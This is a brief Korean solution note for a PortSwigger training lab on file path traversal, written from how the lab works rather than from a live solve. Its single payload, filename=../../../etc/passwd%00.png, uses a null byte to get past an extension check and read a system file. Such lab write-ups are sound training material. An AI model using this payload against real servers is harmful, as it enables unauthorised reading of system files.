# 파일 경로 순회: 확장자 검증을 널 바이트로 우회

- 원문: [Lab](https://portswigger.net/web-security/file-path-traversal/lab-validate-file-extension-null-byte-bypass)
- 난이도: 🟡 중급

> 실제 라이브 인스턴스에서 직접 푼 기록이 아니라, 랩의 동작 방식을 바탕으로 정리한 풀이입니다.
> 테이블·컬럼명, 컬럼 수, 차단 목록 등 구체적인 값은 인스턴스마다 다를 수 있으니 직접 확인하며 맞추세요.

## 목표

확장자(.png 등) 검증을 널 바이트로 우회.

## 풀이

```
filename=../../../etc/passwd%00.png
```

## 포인트

- `%00`이 뒤 확장자를 잘라낸다(옛 플랫폼).
